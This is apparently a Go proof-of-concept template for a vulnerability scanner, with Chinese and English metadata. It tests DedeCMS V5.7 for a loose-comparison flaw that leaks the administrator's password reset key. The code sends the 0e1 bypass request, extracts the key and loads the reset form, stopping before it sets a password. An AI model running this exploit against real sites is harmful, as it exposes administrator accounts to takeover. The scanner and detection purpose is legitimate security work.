//go:build ignore

// @meta:Name=DedeCMS V5.7 前台 safequestion 密码重置链接泄露
// @meta:Level=high
// @meta:Description=DedeCMS V5.7 的 /member/resetpassword.php 在 dopost=safequestion 分支中，使用 PHP 松散比较校验密保问题：提交 safequestion=0e1 与空密保答案即可绕过校验（针对注册时未设置密保问题的用户，其密保值为 0），服务端直接在跳转链接中下发重置密钥 key。
// @meta:Description+=本 POC 先请求 safequestion 分支从响应 Location（或回读页面）中提取 key，再携带 key 访问 dopost=getpasswd 重置页；判定依据为重置页出现 dopost=savepasswd 表单特征（说明 key 校验通过、已进入可修改密码的上下文）。POC 只验证到重置表单可达为止，不提交任何新密码，无破坏性。
// @meta:Description+=判定目标是 uid=1（通常为管理员账户），仅当该账户未设置密保问题时可命中。
// @meta:Solution=升级 DedeCMS 到官方修复版本；密保问题比较改为严格类型比较（===），重置密钥不通过 URL 显式下发，getpasswd 流程要求登录态或附加验证。
// @meta:Lang=php
// @meta:Tags=auth-bypass,info-leak
// @meta:Confidence=80
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=DedeCMS V5.7 safequestion Password Reset Key Disclosure
// @meta:Description.en=DedeCMS V5.7's resetpassword.php uses PHP loose comparison for the security question: submitting safequestion=0e1 with an empty answer bypasses the check for users who never set one, and the reset key is disclosed in the redirect. This POC extracts the key and reaches the getpasswd form; detection is the dopost=savepasswd form marker. The POC stops at the reset form and never submits a new password.
// @meta:Solution.en=Upgrade DedeCMS; use strict comparison for security questions and do not disclose reset keys in URLs.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	// 步骤1：利用 safequestion 松散比较绕过，服务端跳转链接中携带重置密钥 key
	resp := scan.HTTP("GET", base+"/member/resetpassword.php?dopost=safequestion&safequestion=0e1&safeanwser=&id=1", nil, "")
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}

	// key 可能出现在 302 Location 或（跟随重定向后的）页面正文中，两处合并提取
	src := resp.Headers["location"] + "\n" + resp.Body
	key := scan.RegexExtract(src, `[?&]key=([a-z0-9]+)`)
	if key == "" {
		return
	}

	// 步骤2：携带 key 访问 getpasswd 重置页（只到表单可达为止，不提交新密码）
	url2 := base + "/member/resetpassword.php?dopost=getpasswd&id=1&key=" + key
	resp2 := scan.HTTP("GET", url2, nil, "")
	if resp2.Error != "" || resp2.StatusCode == 0 {
		return
	}

	if resp2.StatusCode == 200 && scan.Contains(resp2.Body, "savepasswd") {
		scan.Report(scan.VulnFinding{
			Name:     "DedeCMS V5.7 前台 safequestion 密码重置链接泄露",
			Detail:   "safequestion=0e1 与空密保答案利用 PHP 松散比较绕过校验，uid=1（管理员）的重置密钥 key 在跳转链接中泄露，已成功进入密码重置表单（POC 未提交任何新密码）",
			Evidence: "提取到重置密钥 key=" + key + "，getpasswd 页面返回 dopost=savepasswd 重置表单",
			Level:    "high",
			URL:      url2,
		})
	}
}
